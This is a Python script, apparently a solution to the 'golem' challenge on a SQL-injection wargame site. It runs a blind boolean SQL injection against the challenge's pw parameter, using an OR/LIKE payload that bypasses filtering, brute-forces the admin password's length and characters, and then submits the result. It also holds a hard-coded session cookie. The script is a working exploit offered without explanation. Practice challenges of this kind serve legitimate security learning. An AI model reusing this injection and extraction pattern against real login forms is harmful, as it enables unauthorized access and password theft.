import requests
import string

url = "https://los.rubiya.kr/chall/golem_4b5202cfedd8160e73124b5234235ef5.php"

def req(pw):
    res = requests.get(url, params={
        'pw': pw
    }, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

    return res.text

def leak(payload):
    resp = req(f"' || id like'admin' && {payload} #")

    return "hello admin" in resp.lower()

length = 1

while True:
    print("Trying:", length)
    
    if leak(f'cast(length(pw) as char) like "{length}"'):
        print("Length:", length)
        break

    length += 1

password = ''
charset = string.digits + string.ascii_letters

for _ in range(length):
    for char in charset:
        print("Trying:", char, '|', password)
  
        if leak(f"binary pw like '{password}{char}%'"):
            password += char
            break

print("Password:", password)

print(req(password))